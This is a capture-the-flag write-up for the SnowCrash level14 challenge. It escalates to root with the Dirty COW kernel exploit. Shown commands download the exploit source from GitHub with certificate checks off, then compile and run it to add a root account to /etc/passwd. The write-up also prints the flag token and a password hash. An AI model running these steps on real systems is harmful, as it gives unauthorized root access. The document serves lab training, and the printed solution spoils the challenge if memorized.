# Abstract

```console
level14@SnowCrash:~$ cd /tmp
level14@SnowCrash:/tmp$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
[...]
level14@SnowCrash:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt
level14@SnowCrash:/tmp$ ./dirty password
[...]
level14@SnowCrash:/tmp$ su firefart
Password:
firefart@SnowCrash:~# su flag14
Congratulation. Type getflag to get the key and send it to me the owner of this livecd :)
flag14@SnowCrash:~$ getflag
Check flag.Here is your token : 7QiHafiNa3HVozsaXkawuYrTstxbpABHD8CPnHJ
```

***

# Steps

## Initial indications

```console
level14@SnowCrash:~$ ll
total 0
```

```console
level14@SnowCrash:~$ find / -user flag14 -print 2>/dev/null
level14@SnowCrash:~$
```

## Further indications

We can get additional system information with `uname -a`. 

```console
level14@SnowCrash:~$ uname -a
Linux SnowCrash 3.2.0-89-generic-pae #127-Ubuntu SMP Tue Jul 28 09:52:21 UTC 2015 i686 athlon i386 GNU/Linux
```

This reveals the kernel-version and its release, which is `3.2.0-89-generic-pae`. Linux-Kernel-Versions between release `2.6.22` and `4.8.3` have the well known dirty cow vulnerability. 

## Dirty cow exploit

The dirty cow vulnerability is a local privilege escalation bug that exploits a race condition in the kernels memory-management-subsystem. [[1]](https://en.wikipedia.org/wiki/Dirty_COW) We can use this to gain root access on the VM. [[2]](https://www.youtube.com/watch?v=Lj2YRCXCBv8)

First we need to get a program, that is going to create a new user with root privileges for us. [[3]](https://github.com/firefart/dirtycow)

```console
level14@SnowCrash:~$ cd /tmp
level14@SnowCrash:/tmp$ wget --no-check-certificate https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
--2023-01-02 11:52:55--  https://raw.githubusercontent.com/firefart/dirtycow/master/dirty.c
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 2606:50c0:8002::154, 2606:50c0:8001::154, 2606:50c0:8000::154, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|2606:50c0:8002::154|:443... connected.
WARNING: no certificate subject alternative name matches
	requested host name `raw.githubusercontent.com'.
HTTP request sent, awaiting response... 200 OK
Length: 4815 (4.7K) [text/plain]
Saving to: `dirty.c'

100%[=====================================================================================================>] 4,815       --.-K/s   in 0s

2023-01-02 11:52:55 (61.6 MB/s) - `dirty.c' saved [4815/4815]

```

Then we need to compile our program. 

```console
level14@SnowCrash:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt
```

We run it with the password we want our new user to have as a parameter.

```console
level14@SnowCrash:/tmp$ ./dirty password
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password: password
Complete line:
firefart:fi1IpG9ta02N.:0:0:pwned:/root:/bin/bash

mmap: b7fda000
```

Now we can check if the creation of the new user was successful. 

```console
level14@SnowCrash:/tmp$ cat /etc/passwd
firefart:fi1IpG9ta02N.:0:0:pwned:/root:/bin/bash
/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
syslog:x:101:103::/home/syslog:/bin/false
messagebus:x:102:106::/var/run/dbus:/bin/false
whoopsie:x:103:107::/nonexistent:/bin/false
landscape:x:104:110::/var/lib/landscape:/bin/false
sshd:x:105:65534::/var/run/sshd:/usr/sbin/nologin
level00:x:2000:2000::/home/user/level00:/bin/bash
level01:x:2001:2001::/home/user/level01:/bin/bash
level02:x:2002:2002::/home/user/level02:/bin/bash
level03:x:2003:2003::/home/user/level03:/bin/bash
level04:x:2004:2004::/home/user/level04:/bin/bash
level05:x:2005:2005::/home/user/level05:/bin/bash
level06:x:2006:2006::/home/user/level06:/bin/bash
level07:x:2007:2007::/home/user/level07:/bin/bash
level08:x:2008:2008::/home/user/level08:/bin/bash
level09:x:2009:2009::/home/user/level09:/bin/bash
level10:x:2010:2010::/home/user/level10:/bin/bash
level11:x:2011:2011::/home/user/level11:/bin/bash
level12:x:2012:2012::/home/user/level12:/bin/bash
level13:x:2013:2013::/home/user/level13:/bin/bash
level14:x:2014:2014::/home/user/level14:/bin/bash
flag00:x:3000:3000::/home/flag/flag00:/bin/bash
flag01:42hDRfypTqqnw:3001:3001::/home/flag/flag01:/bin/bash
flag02:x:3002:3002::/home/flag/flag02:/bin/bash
flag03:x:3003:3003::/home/flag/flag03:/bin/bash
flag04:x:3004:3004::/home/flag/flag04:/bin/bash
flag05:x:3005:3005::/home/flag/flag05:/bin/bash
flag06:x:3006:3006::/home/flag/flag06:/bin/bash
flag07:x:3007:3007::/home/flag/flag07:/bin/bash
flag08:x:3008:3008::/home/flag/flag08:/bin/bash
flag09:x:3009:3009::/home/flag/flag09:/bin/bash
flag10:x:3010:3010::/home/flag/flag10:/bin/bash
flag11:x:3011:3011::/home/flag/flag11:/bin/bash
flag12:x:3012:3012::/home/flag/flag12:/bin/bash
flag13:x:3013:3013::/home/flag/flag13:/bin/bash
flag14:x:3014:3014::/home/flag/flag14:/bin/bash
```

As we can see the user _firefart_ has been added and has root privileges. Let's switch to this user with the password we set earlier. 

```console
level14@SnowCrash:/tmp$ su firefart
Password:
firefart@SnowCrash:/tmp#
```

From here we can simply switch the user to _flag14_ and run `getflag`, because we do not need to provide a password when switching from root to another user. 

```console
firefart@SnowCrash:/tmp# su flag14
Congratulation. Type getflag to get the key and send it to me the owner of this livecd :)
flag14@SnowCrash:~$ getflag
Check flag.Here is your token : 7QiHafiNa3HVozsaXkawuYrTstxbpABHD8CPnHJ
```

***

# Sources

[1] [https://en.wikipedia.org/wiki/Dirty_COW](https://en.wikipedia.org/wiki/Dirty_COW)

[2] [https://www.youtube.com/watch?v=Lj2YRCXCBv8](https://www.youtube.com/watch?v=Lj2YRCXCBv8)

[3] [https://github.com/firefart/dirtycow](https://github.com/firefart/dirtycow)

***

# Appendix